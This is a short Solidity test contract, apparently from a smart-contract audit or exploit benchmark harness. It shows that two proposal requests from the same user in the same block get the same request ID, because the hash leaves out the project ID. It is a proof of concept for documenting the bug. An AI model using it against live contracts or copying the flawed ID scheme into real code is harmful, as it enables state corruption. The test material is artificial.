// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_185_L07_r2 is ExhibitHarness {
    address private constant USER = address(0xBEEF);

    function _twoProposals(address user) private returns (bytes32 pid1, bytes32 pid2, bytes32 req1, bytes32 req2) {
        pid1 = keccak256("L07-project-1");
        pid2 = keccak256("L07-project-2");
        string memory recParam = "eyJ0eXBlIjoiREEifQ==";
        string memory url = "app.crestal.network";

        vm.startPrank(user);
        req1 = blueprint.createProjectIDAndProposalRequest(pid1, recParam, url);
        req2 = blueprint.createProjectIDAndProposalRequest(pid2, recParam, url);
        vm.stopPrank();
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_specific_timing", 1);

        _victim(USER);
        _attacker(USER);
        _protocol(address(blueprint));

        (bytes32 pid1, bytes32 pid2, bytes32 req1, bytes32 req2) = _twoProposals(USER);

        assertTrue(req1 != bytes32(0), "first proposal request not created");
        assertTrue(req2 != bytes32(0), "second proposal request not created");

        // Same-block, same-user, same-param proposal requests collide because
        // requestID = keccak256(block.timestamp, userAddress, base64RecParam, chainid)
        // and does NOT include projectId.
        assertEq(req1, req2, "proposal requestIDs should collide");

        (, bytes32 stored1,) = blueprint.getProjectInfo(pid1);
        (, bytes32 stored2,) = blueprint.getProjectInfo(pid2);
        assertEq(stored1, stored2, "two distinct projects share one requestID");
        assertEq(stored1, req1, "stored requestID mismatch");

        assertEq(blueprint.totalProposalRequest(), 2, "two requests counted but only one unique ID");
    }
}

